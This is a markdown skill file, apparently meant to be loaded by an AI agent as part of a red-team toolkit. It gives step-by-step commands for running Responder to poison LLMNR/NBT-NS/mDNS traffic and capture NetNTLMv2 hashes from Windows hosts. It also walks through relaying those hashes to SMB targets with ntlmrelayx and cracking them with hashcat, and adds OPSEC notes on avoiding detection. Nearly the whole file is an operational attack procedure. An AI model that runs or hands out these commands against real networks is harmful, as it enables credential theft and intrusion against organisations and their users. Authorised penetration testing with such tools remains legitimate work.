---
name: "responder-poison"
description: "Capture NTLM hashes via LLMNR/NBT-NS/mDNS poisoning and relay attacks using Responder on internal networks."
tags: ["red-team", "network", "credential-capture", "windows", "mitm"]
---
# responder-poison
LLMNR/NBT-NS/mDNS poisoner and credential capture framework — listens for broadcast name resolution requests and poisons responses to capture NetNTLMv2 hashes from Windows hosts.

## When to use
- "Capture NTLM hashes" / "LLMNR poisoning" / "responder" / "capture creds passively"
- Initial access phase on internal network segment
- Capturing domain credentials without authentication
- Feeding NetNTLMv2 hashes to Hashcat/John for offline cracking
- Combined with ntlmrelayx for NTLM relay attacks

## Prerequisites
- Path: `D:\GoBag\09_SOFTWARE\Security_Tools\Responder\`
- Python 3.x required: `python Responder.py`
- **Requires local admin / elevated to bind to ports 80, 443, 445**
- Best run from Linux/WSL — Windows port conflicts on 445 are common
- ⚠️ VISIBLE ATTACK — poisoning broadcasts is detectable by network monitoring
- Disable SMB and HTTP servers if only capturing, not relaying

## Core commands

```powershell
# Set working directory
cd "D:\GoBag\09_SOFTWARE\Security_Tools\Responder"

# --- BASIC CAPTURE (Windows, may conflict on port 445) ---

# Standard run — listen and poison on network interface
python Responder.py -I Ethernet0

# Specify interface by name (use ipconfig to find interface name)
python Responder.py -I "Local Area Connection"

# Verbose mode (see all requests/responses)
python Responder.py -I Ethernet0 -v

# Disable SMB/HTTP servers (capture only, reduce noise)
python Responder.py -I Ethernet0 --disable-ess

# Run with analysis mode only (no poisoning — passive capture)
python Responder.py -I Ethernet0 -A

# --- COMMON FLAGS ---
# -I <interface>   Network interface to listen on
# -A               Analysis mode (passive, no poisoning)
# -w               Start WPAD rogue proxy server
# -r               Enable answers for netbios wredir queries
# -d               Enable answers for domain DHCP queries
# -f               Fingerprint hosts
# -P               Force NTLM (disable basic auth)
# -v               Verbose

# --- CAPTURED HASHES LOCATION ---
# Logs saved to: Responder/logs/
# Hash files: Responder-Session.log, <hostname>-NTLMv2-*.txt
# View all captured hashes:
Get-ChildItem "D:\GoBag\09_SOFTWARE\Security_Tools\Responder\logs\" | Select-String "NTLMv2"

# --- RELAY ATTACK (combine with impacket ntlmrelayx) ---
# Step 1: Disable SMB and HTTP in Responder.conf (set SMB = Off, HTTP = Off)
# Edit: D:\GoBag\09_SOFTWARE\Security_Tools\Responder\Responder.conf
# [Responder Core] SMB = Off | HTTP = Off

# Step 2: Start ntlmrelayx (in separate terminal)
# python ntlmrelayx.py -t smb://192.168.1.100 -smb2support

# Step 3: Start Responder
python Responder.py -I Ethernet0

# --- FROM WSL/LINUX (recommended for port 445) ---
# sudo python3 Responder.py -I eth0
# sudo python3 Responder.py -I eth0 -v
# sudo python3 Responder.py -I eth0 -w -r -d -f

# --- CRACK CAPTURED HASHES ---
# Copy hash from log file, then:
# hashcat -m 5600 captured_hash.txt D:\GoBag\09_SOFTWARE\Security_Tools\Wordlists\rockyou.txt
# See hashcat-crack skill for full options
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\Responder\`

## OPSEC notes
- LLMNR/NBT-NS poisoning is **loud** — visible to any network monitoring tool
- All modern EDR/NDR solutions detect Responder traffic patterns
- Use `-A` (analysis mode) first to observe traffic without poisoning
- Relay attacks (ntlmrelayx) are stealthier than capture-then-crack
- SMB signing on all hosts prevents relay attacks — check first
- Windows 10/Server 2016+ with LAPS reduces impact of local admin hash relay
- Do not run on production networks without explicit authorization
- Captured hashes in logs are plaintext-equivalent — secure or delete after use

## Keychain keys needed
- None

## Related skills
- impacket-suite
- hashcat-crack
- john-crack
- bettercap-mitm
